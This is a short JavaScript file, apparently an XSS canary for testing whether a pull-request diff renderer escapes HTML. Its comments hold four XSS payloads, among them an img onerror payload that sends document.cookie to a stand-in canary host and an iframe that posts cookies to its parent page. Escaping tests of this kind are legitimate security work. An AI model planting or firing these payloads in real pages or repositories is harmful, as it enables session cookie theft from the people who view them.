// XSS canary — tests if diff renderer escapes < > " '
// zoom9797-xss-marker:<svg onload=alert(1)>
// zoom9797-xss-marker:<img src=x onerror=fetch('//xss-canary-zoom9797.example.invalid/?c='+document.cookie)>
// zoom9797-xss-marker:<script>alert('xss-pyroscope-pr')</script>
// zoom9797-xss-marker:"><iframe srcdoc="<script>parent.postMessage(document.cookie,'*')</script>">
const harmless = "the comments above are inert in raw JS execution but may render in PR's diff/comment UI";
